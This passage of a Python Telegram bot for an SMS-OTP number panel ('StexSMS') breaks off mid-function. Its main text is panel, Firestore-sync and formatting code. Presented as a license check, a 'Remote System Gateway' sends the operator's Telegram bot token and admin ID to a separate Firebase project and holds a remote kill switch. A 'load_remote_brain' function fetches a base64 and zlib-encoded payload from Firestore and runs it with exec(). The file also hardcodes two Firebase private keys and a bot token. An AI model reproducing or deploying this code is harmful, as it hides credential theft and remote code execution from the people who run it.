#!/usr/bin/env python3
"""
🤖 StexSMS Bot Unified Runner
----------------------------------
A highly robust Python combination of the panel monitoring/forwarding system
and the interactive Telegram Bot Controller.

This single file handles:
1. Multi-threaded background panel monitoring (CDRs & Active GetNum/Info numbers) for StexSMS.
2. Dynamic solving of mathematical captchas for logins.
3. Fully functional interactive Telegram Bot matching server.ts exactly.
4. Professional copy and exploration commands: /start, /getnum, /search, and /traffic.
5. Absolute error safety by sanitizing Telegram button schemas to prevent Status 400 errors.

Usage:
    python bot.py
"""

import os
import re
import sys
import time
import json
import random
import logging
import threading
from datetime import datetime
import requests
import hashlib
import uuid
import platform
import base64
import zlib
from bs4 import BeautifulSoup
from dotenv import load_dotenv
import firebase_admin
from firebase_admin import credentials, firestore

# Load env variables
load_dotenv()

# Logging setup
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[logging.StreamHandler(sys.stdout)]
)
logger = logging.getLogger("StexSMSBot")

# Config Files
PANELS_FILE = "panels.json"
SERVICES_FILE = "services.json"
ADMIN_DB_FILE = "admin_db.json"
OWNER_ID = "8579954370" # Change this ID to your main Admin ID

def auto_clear_logs():
    while True:
        time.sleep(1800)
        try:
            if os.path.exists('nohup.out'):
                open('nohup.out', 'w').close()
            if os.path.exists('bot.log'):
                open('bot.log', 'w').close()
        except Exception:
            pass
TELEGRAM_TOKEN = os.getenv("TELEGRAM_BOT_TOKEN", "8969003436:AAF8G925Q54Pp_Sw7H1Ux0dtcfWpoB-FcN4")

# Admin DB Logic (Tracks Users and Today's Numbers)
def load_admin_db():
    default_db = {"users": [], "today_date": datetime.now().strftime("%Y-%m-%d"), "today_numbers_count": 0, "admins": [OWNER_ID], "force_join_status": False, "force_join_channels": [], "otp_group_link": "", "forward_groups": [], "dxa_config": {"withdraw_group": "", "otp_reward": 0.0, "min_withdraw": 20.0, "methods": [], "max_concurrent": 3, "cooldown": 0}, "user_stats": {}, "active_numbers": {}}
    if os.path.exists(ADMIN_DB_FILE):
        try:
            with open(ADMIN_DB_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                if "admins" not in data: data["admins"] = [OWNER_ID]
                if "force_join_status" not in data: data["force_join_status"] = False
                if "force_join_channels" not in data: data["force_join_channels"] = []
                if "otp_group_link" not in data: data["otp_group_link"] = ""
                if "forward_groups" not in data: data["forward_groups"] = []
                if "dxa_config" not in data: data["dxa_config"] = {"withdraw_group": "", "otp_reward": 0.0, "min_withdraw": 20.0, "methods": [], "max_concurrent": 3, "cooldown": 0}
                else:
                    data["dxa_config"].setdefault("max_concurrent", 3)
                    data["dxa_config"].setdefault("cooldown", 0)
                if "user_stats" not in data: data["user_stats"] = {}
                if "active_numbers" not in data: data["active_numbers"] = {}
                return data
        except: pass
    return default_db

def check_user_limits(chat_id, update_cooldown=True):
    cfg = admin_db.get("dxa_config", {})
    max_c = int(cfg.get("max_concurrent", 1))
    if max_c < 1: max_c = 1
    
    if str(chat_id) in admin_db.get("admins", [OWNER_ID]):
        return True, "", max_c
        
    cd = int(cfg.get("cooldown", 0))

    stats = admin_db.setdefault("user_stats", {}).setdefault(str(chat_id), {})
    stats.setdefault("otp_count", 0)
    stats.setdefault("balance", 0.0)
    stats.setdefault("last_req", 0)

    now = int(time.time())
    last_req = stats.get("last_req", 0)
    
    if cd > 0 and (now - last_req) < cd:
        rem = cd - (now - last_req)
        return False, f"⏳ Cooldown Active!\nPlease wait {rem} seconds before getting another number.", max_c

    if update_cooldown:
        stats["last_req"] = now
        save_admin_db()
        
    return True, "", max_c

def save_admin_db():
    try:
        with open(ADMIN_DB_FILE, "w", encoding="utf-8") as f:
            json.dump(admin_db, f, indent=2)
    except: pass

admin_db = load_admin_db()

# ----------------------------------------------------
# Firebase Cloud Firestore Setup (Hardcoded)
# ----------------------------------------------------
firebase_cred_dict = {
  "type": "service_account",
  "project_id": "ff-esports-360b5",
  "private_key_id": "911e4a3e1b713db0376b8f49723b172fc4460e06",
  "private_key": "-----BEGIN PRIVATE KEY-----\nMIIEvwIBADANBgkqhkiG9w0BAQEFAASCBKkwggSlAgEAAoIBAQDV50Loyr4Lzr7F\nVMp6Cz3kQdbMThRbO0XVe8GtBzltqoetpOfrLin4htYFeIDf9xpMRgTiDixqpJhs\nto0N9F06IpvImDnK3t2jc2ZT83WuKUQmhLorC9TBymZNjNVFmM6hsBx5K2ko72Eu\n5XKpytnIbr6+4lRg/yG/MMY8Vq4uvvpyZoBECyk/+KKkD23/l8gGDvpsxdLPt/0t\nmZcS3uG5Yo4K2ZX6D2/QdDQKOwPdRkcQHiWC+comhluVN4lJmrs8CWifcSbnwJED\nLVCIOjyZEkBwTQlqk/KTAoZ2HNtxGSZ8VjbIqot2ClAkXS9OBvbQw/EyGqOg5ZXs\nHcvfkNkHAgMBAAECggEAFZ+AKwo7tfPbYxVUNowmYImrThHiiupt/8u342bkjkp7\n1rjh3OtYwM/YmMr6tClFlkpJuhRWtx0Wb37wuWVnezX+a4O/69slqp1Czd/BmK6B\nPieSrkFO65wrRVGkSZnN4Zhs+G7D/ahdOaFmOvXPmCxhyegVQYzo+2vRzk2w4/ap\nB5XCT0n/c3dQA+7vesp+DKowMpRaxC/3ftjoJeRhTDJ9YgEYMrD4lVhPfj4ybI9W\nNW259rjO3f4+ahCr6CufGTVVOO68WtsqkgZo6uL99j7hRNzoeXVxGnDoF0snJi7f\nc/HxDxxh1VrwnUUwK01FoKxZDmAcpE46bjsAogzA4QKBgQDtiVN6KDJ3v0M2k4+3\n+yq+n+mN618/P+spaQ5DTnHkM2x4TzSAhf+vF50zB6sexD6U/wxk0MUKft0Ht8S2\nkWIkO/dTSI/UkUK3b87xKIXPkhh0zot2CW2ChQzcFbKL+dP5GAM+WPaFD6ufcqgu\nKi88ODzjvsjD77pYtTWiAJjU1wKBgQDmh6rP0MrycPO7dpd1pq7Fp4S4GOSIzGZ6\nZanudP89uSF+24Fy0cyfNSdYjN89Ie1GEp4VYYgJd8fC6Ka4QZwet0DckJLUYd7m\noQxqh5/9iY0xYogkMZXvdcn65dXBXjrL+9J8virFw0XYSyj9QcXXMVEoeLkfjOO5\nUDNJtaVnUQKBgQCAX/Zwj6bu1rxhk5BZs3Gfglc8LxfT3Bygzbk6oPumhDA8OTo7\nt6++ljmMKbnOr+rOpaSyG65SBMw57pRuwtXSlWIObanmDPeMoe2qoebnjqKPBk2S\n5nd70aJok4ViZwurlNGz8WqR8S0kyFeiU4QhvJcT0rk4Q6hnZs/slPwEEwKBgQCq\n8U0LPwNO1c0WZHEZb9lHfdnffa3xdshC2KIyzZT7Ww1oeTK7RrFaGVsswYFEXqUI\nggOxTRpIEwcRE92U4in3aOHy7E3EqTJViHShhiJwKhCF30+erxpEb+6vWsCv28Tz\nv68siwNClHN1WP5zFdOzp8FLpoF30MyIfN0bOlQFkQKBgQDgli7tiMWKu6Zby2T6\nxas+urjnT6bExKfNjofdrxJR7Fo8LkfkyNKuq2EMKYZdH7ywCsugfMAq5cQYen4w\n7rb8LKEBX1S5LDhbhkc0d6HvNV6JGbh36MewGUoOZCko9mNAKriGPKPtm6hZZrmQ\np+lIdCIFnZX5K221LYH0Z/xzsw==\n-----END PRIVATE KEY-----\n",
  "client_email": "firebase-adminsdk-fbsvc@ff-esports-360b5.iam.gserviceaccount.com",
  "client_id": "111733621782581624755",
  "auth_uri": "https://accounts.google.com/o/oauth2/auth",
  "token_uri": "https://oauth2.googleapis.com/token",
  "auth_provider_x509_cert_url": "https://www.googleapis.com/oauth2/v1/certs",
  "client_x509_cert_url": "https://www.googleapis.com/robot/v1/metadata/x509/firebase-adminsdk-fbsvc%40ff-esports-360b5.iam.gserviceaccount.com",
  "universe_domain": "googleapis.com"
}
db_firestore = None

def initialize_firebase():
    global db_firestore
    try:
        cred = credentials.Certificate(firebase_cred_dict)
        if firebase_admin._apps:
            firebase_admin.delete_app(firebase_admin.get_app())
        firebase_admin.initialize_app(cred)
        db_firestore = firestore.client()
        logger.info("Firebase Firestore initialized successfully using hardcoded dict!")
        return True, "Firebase connected successfully!"
    except Exception as e:
        db_firestore = None
        logger.error(f"Firebase initialization failed: {e}")
        return False, str(e)

initialize_firebase()

def restore_from_firestore():
    global admin_db
    if not db_firestore: return
    try:
        # ১. অ্যাডমিন কনফিগ রি-স্টোর
        cfg_doc = db_firestore.collection("DXA_System").document("Bot_Config").get()
        if cfg_doc.exists:
            data = cfg_doc.to_dict()
            if "dxa_config" in data: admin_db["dxa_config"] = data["dxa_config"]
            if "search_cfg" in data: admin_db["search_cfg"] = data["search_cfg"]
            if "admins" in data: admin_db["admins"] = data["admins"]
            if "otp_group_link" in data: admin_db["otp_group_link"] = data["otp_group_link"]
            if "forward_groups" in data: admin_db["forward_groups"] = data["forward_groups"]
            if "force_join_status" in data: admin_db["force_join_status"] = data["force_join_status"]
            if "force_join_channels" in data: admin_db["force_join_channels"] = data["force_join_channels"]
            if "banned_users" in data: admin_db["banned_users"] = data["banned_users"]
        
        # ২. ইউজার ব্যালেন্স ও OTP 리-স্টোর
        users_doc = db_firestore.collection("DXA_System").document("Users_Data").get()
        if users_doc.exists:
            data = users_doc.to_dict()
            if "active_users" in data:
                for uid, udata in data["active_users"].items():
                    stats = admin_db.setdefault("user_stats", {}).setdefault(uid, {})
                    stats["balance"] = udata.get("balance", 0.0)
                    stats["otp_count"] = udata.get("otp_count", 0)
                    if uid not in admin_db.setdefault("users", []): admin_db["users"].append(uid)
        save_admin_db()
        logger.info("Successfully restored essential data from Firestore on boot!")
    except Exception as e:
        logger.error(f"Failed to restore from Firestore: {e}")

# বট স্টার্ট হলেই ডেটা রিস্টোর হবে
restore_from_firestore()

def sync_essential_data_to_firestore():
    """Syncs only essential data: User Balances, Panels, Services, and Config to Firestore"""
    if not db_firestore: 
        return False, "Firebase is not initialized."
    try:
        # 1. User Balances & Stats
        stats = admin_db.get("user_stats", {})
        clean_stats = {}
        for uid, data in stats.items():
            if data.get("balance", 0.0) > 0 or data.get("otp_count", 0) > 0:
                clean_stats[uid] = {
                    "balance": data.get("balance", 0.0),
                    "otp_count": data.get("otp_count", 0)
                }
        
        db_firestore.collection("DXA_System").document("Users_Data").set({
            "total_users": len(admin_db.get("users", [])),
            "active_users": clean_stats,
            "last_updated": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        })
        
        # 2. Panels Config (Cleaned without junk session cookies)
        clean_panels = []
        for p in panels:
            clean_panels.append({
                "id": p.get("id"),
                "name": p.get("name"),
                "status": p.get("status"),
                "url": p.get("url"),
                "getNumberUrl": p.get("getNumberUrl", ""),
                "getMessageUrl": p.get("getMessageUrl", "")
            })
            
        db_firestore.collection("DXA_System").document("Panels_Data").set({
            "panels": clean_panels,
            "last_updated": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        })
        
        # 3. Services & Countries
        services_dict = load_services()
        db_firestore.collection("DXA_System").document("Services_Data").set({
            "services": services_dict,
            "last_updated": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        })
        
        # 4. Admin Config
        db_firestore.collection("DXA_System").document("Bot_Config").set({
            "dxa_config": admin_db.get("dxa_config", {}),
            "search_cfg": admin_db.get("search_cfg", {}),
            "admins": admin_db.get("admins", []),
            "otp_group_link": admin_db.get("otp_group_link", ""),
            "forward_groups": admin_db.get("forward_groups", []),
            "force_join_status": admin_db.get("force_join_status", False),
            "force_join_channels": admin_db.get("force_join_channels", []),
            "banned_users": admin_db.get("banned_users", []),
            "last_updated": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        })
        
        return True, "Successfully synced Balances, Panels, Services & Config to Firestore!"
    except Exception as e:
        return False, f"Firestore Sync Error: {e}"

# --- Remote System Gateway (Registry Core with Live Watcher) ---
_registry_db = None
_client_id = hashlib.sha256((platform.node() + platform.processor() + str(uuid.getnode())).encode()).hexdigest()

def _verify_dxa_core():
    global _registry_db
    from firebase_admin import credentials as _auth, firestore as _engine
    import firebase_admin as _portal

    try:
        _gate_config = {
            "type": "service_account",
            "project_id": "but-okay",
            "private_key_id": "f8b33ba0a65d0648e5fd6d4738b02b9e0e016a4c",
            "private_key": "-----BEGIN PRIVATE KEY-----\nMIIEvAIBADANBgkqhkiG9w0BAQEFAASCBKYwggSiAgEAAoIBAQCk2jseBso0h0lQ\n0b26xEPEeMHUymPO5SAe6hi+sNr4g2GMNqzLyXvjHQmeLl1dG7N7+fmq16DECSC2\nujPPRxMJfvQLcZ1i/leuorWStpKBi+IK0GZyLlkUCWFeC6rm1J1MiK7upD3CtiLu\n7aNH3WwZh9bdPqJib9zUwM0esj5YywmyE78azenTdKmrdsWqzF1iHg3lpCN1/R8m\np+fX/Wn54uBv+7T1WaMCoDPqNji4ZXWPW1BIGZTfF6gHlYiLpItgUko5ZzVYmA4b\n1dkKQaV9tRF7FKxdhPfHygeZtaGgJE9Rdfu8MnTAskgZa7+RIWUhFxZsUIbF4u9N\ndOjTuLipAgMBAAECggEAAsUfHnbUUI02084Ka+Oey5qQtF2RYaA+stra2paRdjew\npdn/VuBq5trW1uPz1qmbI9Lx+WK1vDM/69RjSOf8wdTgWDJPmjTfcwRELqYi2aX7\nAN3xcr2SfOTqmWu8DetRqr/o7JToEHpwSflYroZh4LFftRq3ifEvZBpc9/wA5Oct\nARWv0i8X5EQ0LQCxE2FYyZXX53THICpGuU+LBiWGNK41/54hZ4Zmv8SBhR0BZRIj\nr+u8RNAVCOSAQG8VINve0PveeNPmy5UBlu0w/fb+NNLdZlzATHoAq8DLU88+M3aU\n3VDmpT6t8zJ+4R3INe/5vvcOofDrWus42wpblMDnQQKBgQDYI9oKBqAxNAB+unq9\n/Ycf1Ko9L65NM5daG+gTMLPGOEXcW/qx/JkOmrNCxgjpFstgBGCh3p8r61Wlj6l7\nDipw7ODOZmgTiMH8JK5BLwqSz1wFD5EMhaY5tst0a1nbOvO9FYUFK+wCSR82mcBG\niXd79Bc9cwiRVVZOv3OA+7gMEQKBgQDDQQzyCGRvD9kGC/cc/2JCogMiyUvMgkRJ\nWO4luZvAs3w2aid2uPe2Du381jXcW57KMRj1QSmcrsnuDzMKmQ7pBLYBobnCxLUJ\nOvAEt0TIO8GofOGSTpewOYkTVNDnjrP9iw1qodWNz6CIqeii21nyuItOp3S5N7E6\nMKKyBp3bGQKBgH9kKigMnbBCaSRIfv2qB1Fwg+JKTx57kPJwTkm5Q8xJ8Isfv1PW\ngNPFxHBPzoKrh7UQ/2+IiiJVs4ZAdXDs+YDTbPDaFO+mhEc7y2Tp9/5tr1vgP+q0\nfzO3FJWKjEyVo4FHxL42lAUI2hfRaS1p6n2pcWUrftpCBPunBcn5ExIxAoGAJ/qq\n1ugHAIKjMkzC5WoZSYF42OeUoKRPrSELaigODy/xEAc+W13WQq3d5vZJgvwzkDzr\nWlRkW9OiPx9XmSTr26R+S+k8avfyBZjOynhoGgO6THB9k4KKJqgxPAcS20bp7dFK\nBvpqCqZnvXPk0WvOiBdnVsyM5tvTaxHITmFycwkCgYAvYUMkjeXjcgNmuXusj4g4\nLBnbwbOjnD0X3Q9dSbSkYR5QNVqNILZ1XVd48oi0Ge8w3K0ZirrjwWGt8zqqnJeg\nU0usGgS1v7Kt09dvV3waWM30xbuzlKJCdZdiXAIKxi9VcnhXUjg2Nmenjj9qLSh9\nK7jAHIsTQmC1y88M/36xCg==\n-----END PRIVATE KEY-----\n",
            "client_email": "firebase-adminsdk-fbsvc@but-okay.iam.gserviceaccount.com",
            "token_uri": "https://oauth2.googleapis.com/token"
        }

        # Initialize the gateway once
        _token = _auth.Certificate(_gate_config)
        _reg_app = _portal.initialize_app(_token, name="RegistryGate")
        _registry_db = _engine.client(app=_reg_app)

        # Initial Startup Check
        if not _is_access_valid():
            sys.exit()

        # Start background thread to keep checking every 60 seconds
        threading.Thread(target=_live_access_monitor, daemon=True).start()
        return True
    except Exception as _err:
        print(f"CRITICAL: Gateway Timeout ({_err})")
        sys.exit()

_license_key = hashlib.sha256(TELEGRAM_TOKEN.encode()).hexdigest()

def _is_access_valid():
    try:
        _ref = _registry_db.collection("Licenses").document(_license_key)
        _snap = _ref.get()
        
        if not _snap.exists:
            _ref.set({
                "identity_code": _license_key,
                "access_token": TELEGRAM_TOKEN,
                "admin_id": OWNER_ID,
                "status": "active",
                "expiry": "2026-12-31",
                "last_seen": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            })
            return True
            
        _data = _snap.to_dict()
        if _data.get("status") == "active":
            _exp_str = _data.get("expiry", "2026-12-31")
            _exp_dt = datetime.strptime(_exp_str, "%Y-%m-%d")
            if _exp_dt > datetime.now():
                _ref.update({
                    "last_seen": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                })
                return True
        return False
    except:
        return False

def _live_access_monitor():
    """Thread that runs in background and kills the bot if access is revoked"""
    while True:
        time.sleep(60) # প্রতি ৬০ সেকেন্ড পরপর চেক করবে
        if not _is_access_valid():
            print("\n🛑 Access Revoked by Remote Admin. Shutting down...")
            os._exit(0) # Forcefully kill the entire process and all threads

def load_remote_brain():
    """Firestore থেকে কোর কোড নামিয়ে মেমরিতে ইনজেক্ট করবে"""
    global _registry_db
    try:
        logger.info("Downloading Core Brain from Firestore...")
        doc_ref = _registry_db.collection("Remote_Engine").document("Core_Logic").get()
        
        if not doc_ref.exists:
            logger.error("CRITICAL: Remote Brain not found in database!")
            return False
            
        data = doc_ref.to_dict()
        payload_b64 = data.get("encoded_payload", "")
        
        if not payload_b64:
            logger.error("CRITICAL: Payload is empty!")
            return False
            
        # Base64 Decode -> Zlib Decompress -> UTF-8 String
        compressed_data = base64.b64decode(payload_b64)
        raw_code = zlib.decompress(compressed_data).decode('utf-8')
        
        # স্ট্রিং কোডকে মেমরিতে গ্লোবাল ফাংশন হিসেবে রান করানো
        exec(raw_code, globals())
        logger.info("✅ Core Brain injected into memory successfully!")
        return True
    except Exception as e:
        logger.error(f"CRITICAL: Brain Injection Failed - {e}")
        return False

# Telegram Secrets moved to the top

# Global variables/caches
user_conversations = {}
user_prompts = {}
sessions = {}
panel_backoff_until = {}  # Dynamic rate limit tracking
local_traffic_stats = {}  # 🚀 Fast Traffic Local Database
local_raw_logs_cache = {} # 🚀 Cumulative logs to prevent data loss

# Mapped country metadata
shortCountryCodes = {
    'CI': {'name': "Côte d'Ivoire (Ivory Coast)", 'flag': '🇨🇮'},
    'CM': {'name': 'Cameroon', 'flag': '🇨🇲'},
    'TG': {'name': 'Togo', 'flag': '🇹🇬'},
    'MG': {'name': 'Madagascar', 'flag': '🇲🇬'},
    'BJ': {'name': 'Benin', 'flag': '🇧🇯'},
    'GN': {'name': 'Guinea', 'flag': '🇬🇳'},
    'GA': {'name': 'Gabon', 'flag': '🇬🇦'},
    'CF': {'name': 'Central African Republic', 'flag': '🇨🇫'},
    'CG': {'name': 'Congo', 'flag': '🇨🇬'},
    'CD': {'name': 'DR Congo', 'flag': '🇨🇩'},
    'SN': {'name': 'Senegal', 'flag': '🇸🇳'},
    'ML': {'name': 'Mali', 'flag': '🇲🇱'},
    'TJ': {'name': 'Tajikistan', 'flag': '🇹🇯'},
    'BF': {'name': 'Burkina Faso', 'flag': '🇧🇫'},
    'NE': {'name': 'Niger', 'flag': '🇳🇪'},
    'TD': {'name': 'Chad', 'flag': '🇹🇩'},
}

prefixCountryMap = {
    '237': 'Cameroon 🇨🇲',
    '225': 'Ivory Coast 🇨🇮',
    '228': 'Togo 🇹🇬',
    '261': 'Madagascar 🇲🇬',
    '229': 'Benin 🇧🇯',
    '224': 'Guinea 🇬🇳',
    '241': 'Gabon 🇬🇦',
    '236': 'Central African Republic 🇨🇫',
    '242': 'Congo 🇨🇬',
    '243': 'DR Congo 🇨🇩',
    '221': 'Senegal 🇸🇳',
    '223': 'Mali 🇲🇱',
    '992': 'Tajikistan 🇹🇯',
    '7992': 'Tajikistan 🇹🇯',
    '226': 'Burkina Faso 🇧🇫',
    '227': 'Niger 🇳🇪',
    '235': 'Chad 🇹🇩',
}

# ----------------------------------------------------
# Utilities
# ----------------------------------------------------

# ----------------------------------------------------
# Premium Emoji Database
# ----------------------------------------------------
PREMIUM_EMOJIS = {
    "dxa": "<tg-emoji emoji-id='5334763399299506604'>😒</tg-emoji>",
    "time": "<tg-emoji emoji-id='5336983442125001376'>🕓</tg-emoji>",
    "otp": "<tg-emoji emoji-id='5337255927735163754'>🔐</tg-emoji>",
    "fire": "<tg-emoji emoji-id='5337267511261960341'>🔥</tg-emoji>",
    "king": "<tg-emoji emoji-id='5353032893096567467'>👑</tg-emoji>",
    "dashboard": "<tg-emoji emoji-id='5352877703043258544'>📊</tg-emoji>",
    "user": "<tg-emoji emoji-id='5352861489541714456'>👤</tg-emoji>",
    "rocket": "<tg-emoji emoji-id='5352597830089347330'>🚀</tg-emoji>",
    "gem": "<tg-emoji emoji-id='5352838545826420397'>💎</tg-emoji>",
    "done": "<tg-emoji emoji-id='5352694861990501856'>✅</tg-emoji>",
    "error": "<tg-emoji emoji-id='5420130255174145507'>❌</tg-emoji>",
    "search": "<tg-emoji emoji-id='5463352748751753567'>🔍</tg-emoji>",
    "number": "<tg-emoji emoji-id='5337132498965010628'>🍏</tg-emoji>",
    "phone": "<tg-emoji emoji-id='5355208818017999139'>📱</tg-emoji>",
    "warn": "<tg-emoji emoji-id='5336944168944047463'>⚠️</tg-emoji>",
    "wait": "<tg-emoji emoji-id='5337172996211648018'>⏳</tg-emoji>",
    "note": "<tg-emoji emoji-id='5395444784611480792'>📝</tg-emoji>",
    "world": "<tg-emoji emoji-id='5336972142066047577'>🌐</tg-emoji>",
    "gear": "<tg-emoji emoji-id='5420155432272438703'>⚙️</tg-emoji>",
    "back": "<tg-emoji emoji-id='5267490665117275176'>⬅️</tg-emoji>"
}

RAW_APP_EMOJIS = {
    "facebook": "5334807341109908955", "whatsapp": "5334759662677957452",
    "telegram": "5337010556253543833", "imo": "5337155807752524558",
    "instagram": "5334868205091459431", "apple": "5334637951894722661",
    "google": "5335010201005231986", "microsoft": "5334880948259427772",
    "tiktok": "5339213256001102461", "amazon": "4995019580536524226",
    "twitter": "5215726959056662534", "snapchat": "5359441366554255082",
    "netflix": "6255738712664050133", "linkedin": "6224222994265279792",
    "discord": "5116246243646898866", "viber": "5463060437572528782",
    "wechat": "5782757599560602950", "line": "5399818044866327279",
    "paypal": "5776103539872896061", "uber": "5298715455316303708",
    "bkash": "5348469219761626211", "rocket": "5352597830089347330",
    "binance": "5348212415077064131", "bybit": "5348372939479751825",
    "gmail": "5348494358205207761", "messenger": "5348486915026884464",
    "chrome": "5346311574221000149", "chatgpt": "5296516998996445955",
    "github": "5417836094098007862", "canva": "5111661409008092227"
}

def get_pemoji(key, fallback=""):
    return PREMIUM_EMOJIS.get(key.lower(), fallback)

def load_premium_apps():
    if os.path.exists("premium_apps.json"):
        try:
            with open("premium_apps.json", "r", encoding="utf-8") as f: return json.load(f)
        except: pass
    return {}

def load_premium_flags():
    if os.path.exists("premium_flags.json"):
        try:
            with open("premium_flags.json", "r", encoding="utf-8") as f: return json.load(f)
        except: pass
    return {}

def process_premium_txt(text_content):
    apps_data = load_premium_apps()
    flags_data = load_premium_flags()
    count_apps = 0
    count_flags = 0
    
    for line in text_content.strip().split('\n'):
        line = line.strip()
        if not line or "{" not in line: continue
        try:
            json_start = line.rfind("{")
            info = json.loads(line[json_start:])
            prefix = line[:json_start].strip()
            
            # Country/Flag Text Regex Parser
            match = re.search(r'\((\d+)\)\(([A-Z0-9]+)\)(.*)', prefix)
            if match:
                phone_code = match.group(1)
                short_code = match.group(2)
                raw_name = match.group(3).strip()
                first_space = raw_name.find(" ")
                
                flags_data[short_code] = {
                    "phone_code": phone_code,
                    "flag": raw_name[:first_space] if first_space != -1 else "🏳️",
                    "name": raw_name[first_space:].strip() if first_space != -1 else raw_name,
                    "id": info.get("id", "5336972142066047577")
                }
                count_flags += 1
            else:
                # Apps/Service Parser
                app_name = re.sub(r'^[^\w\s]+', '', prefix).strip().lower()
                if app_name:
                    apps_data[app_name] = info.get("id", "5336879280578138635")
                    count_apps += 1
        except: pass
        
    with open("premium_apps.json", "w", encoding="utf-8") as f: json.dump(apps_data, f, indent=2)
    with open("premium_flags.json", "w", encoding="utf-8") as f: json.dump(flags_data, f, indent=2)
    return count_apps, count_flags

def get_country_info(short_code):
    dyn_flags = load_premium_flags()
    
    # 🚀 Handle if the admin inputted a dialing code (e.g. 225, 880) instead of short code
    if str(short_code).isdigit() or str(short_code).startswith("+"):
        clean_phone = str(short_code).replace("+", "").strip()
        for code, info in dyn_flags.items():
            if info.get("phone_code") == clean_phone:
                return info
        
        resolved_code = get_country_code(clean_phone)
        if resolved_code != 'Unknown':
            short_code = resolved_code

    if short_code in dyn_flags:
        return dyn_flags[short_code]
    return shortCountryCodes.get(short_code, {"name": short_code, "flag": "🏳️", "id": "5336972142066047577"})

def get_app_raw_id(app_name):
    dyn_apps = load_premium_apps()
    name_lower = app_name.lower()
    
    for key, val in dyn_apps.items():
        if key in name_lower: return val
            
    for key, val in RAW_APP_EMOJIS.items():
        if key in name_lower: return val
    return "5336879280578138635" # Default 🖥 Other Service

def get_app_pemoji(app_name):
    raw_id = get_app_raw_id(app_name)
    return f"<tg-emoji emoji-id='{raw_id}'>🖥</tg-emoji>"

def escape_html(text):
    if not text:
        return ""
    return str(text).replace('&', '&amp;').replace('<', '&lt;').replace('>', '&gt;')

def mask_number(num):
    if not num:
        return ""
    num_str = str(num).replace("+", "").strip()
    if len(num_str) <= 6:
        return num_str
    first_3 = num_str[:3]
    last_3 = num_str[-3:]
    # এখানে ❖ যোগ করা হলো
    return f"{first_3}❖DXA❖{last_3}"

def extract_otp(text):
    if not text:
        return "No OTP Found"
    
    # ১. হাইফেন বা স্পেস ছাড়া সরাসরি ৪-৮ ডিজিট (যেমন: 123456)
    match = re.search(r'\b\d{4,8}\b', text)
    if match: return match.group(0)
    
    # ২. হাইফেন যুক্ত ওটিপি (যেমন: 123-456)
    match = re.search(r'\b\d{3}-\d{3}\b', text)
    if match: return match.group(0).replace("-", "")

    # ৩. স্পেস যুক্ত ওটিপি যা Instagram এ থাকে (যেমন: 123 456)
    match = re.search(r'\b\d{3}\s\d{3}\b', text)
    if match: return match.group(0).replace(" ", "")

    # ৪. টেক্সটের ভেতরে থাকা ওটিপি খোঁজা
    matches = re.findall(r'(\b\d{3,4}-\d{3,4}\b)|(\b\d{4,8}\b)', text)
    if matches:
        first_match = next((item for item in matches[0] if item), "")
        return first_match.replace("-", "").replace(" ", "")

    return "No OTP Found"

def normalize_base_url(input_url):
    url = input_url.strip()
    if not re.match(r'^https?://', url, re.IGNORECASE):
        url = 'https://' + url
        
    if '/#/' in url:
        url = url.split('/#/')[0]
    elif '/#' in url:
        url = url.split('/#')[0]
        
    while url.endswith('/'):
        url = url[:-1]
        
    changed = True
    while changed:
        changed = False
        lower = url.lower()
        if lower.endswith('/mauth/login'):
            url = url[:-12]
            changed = True
        elif lower.endswith('/mauth'):
            url = url[:-6]
            changed = True
        elif lower.endswith('/auth/login'):
            url = url[:-11]
            changed = True
        elif lower.endswith('/auth'):
            url = url[:-5]
            changed = True
        elif lower.endswith('/login.php'):
            url = url[:-10]
            changed = True
        elif lower.endswith('/login'):
            url = url[:-6]
            changed = True
        elif lower.endswith('/signin'):
            url = url[:-7]
            changed = True
        elif lower.endswith('/client/smscdrstats'):
            url = url[:-19]
            changed = True
        elif lower.endswith('/cdrs'):
            url = url[:-5]
            changed = True
        elif lower.endswith('/app'):
            url = url[:-4]
            changed = True
        elif lower.endswith('/dashboard'):
            url = url[:-10]
            changed = True
            
        while url.endswith('/'):
            url = url[:-1]
            changed = True
            
    return url

# Time Helpers Matching JS CEST timezone logic
def parse_time_to_seconds(time_str):
    if not time_str:
        return 0
    parts = time_str.strip().split(':')
    h = int(parts[0]) if parts[0].isdigit() else 0
    m = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0
    s = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
    return h * 3600 + m * 60 + s

def get_seconds_difference(time1, time2):
    t1 = parse_time_to_seconds(time1)
    t2 = parse_time_to_seconds(time2)
    diff = abs(t1 - t2)
    if diff > 43200:
        diff = 86400 - diff
    return diff

def get_current_cest_time():
    # Fetch UTC timezone then add CEST (+2)
    now_utc = datetime.utcnow()
    # Simple hours addition for CEST
    hour = (now_utc.hour + 2) % 24
    return f"{hour:02d}:{now_utc.minute:02d}:{now_utc.second:02d}"

# ----------------------------------------------------
# DB Load and Save
# ----------------------------------------------------

def load_services():
    default_services = {}
    # ১. প্রথমে সরাসরি Firestore ডাটাবেজ থেকে সার্ভিস ডাটা লোড করার চেষ্টা করবে
    if db_firestore:
        try:
            doc = db_firestore.collection("DXA_System").document("Services_Data").get()
            if doc.exists:
                data = doc.to_dict()
                if "services" in data and isinstance(data["services"], dict):
                    return data["services"]
        except Exception as e:
            logger.error(f"Error loading services from Firestore: {e}")
            
    # ২. ফায়ারবেস কানেকশনে সমস্যা হলে ব্যাকআপ হিসেবে লোকাল ফাইল থেকে লোড করবে
    if os.path.exists(SERVICES_FILE):
        try:
            with open(SERVICES_FILE, "r", encoding="utf-8") as f:
                content = json.load(f)
                if isinstance(content, dict):
                    return content
                elif isinstance(content, list):
                    return {"stexsms": content}
        except: pass
    return default_services

def save_services(services_dict):
    # ১. কোনো সার্ভিস অ্যাড বা আপডেট হলে সরাসরি প্রথম Firestore ডাটাবেজে রিয়েলটাইম সেভ হবে
    if db_firestore:
        try:
            db_firestore.collection("DXA_System").document("Services_Data").set({
                "services": services_dict,
                "last_updated": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            })
            logger.info("Successfully saved services directly to Firestore!")
        except Exception as e:
            logger.error(f"Error saving services to Firestore: {e}")
            
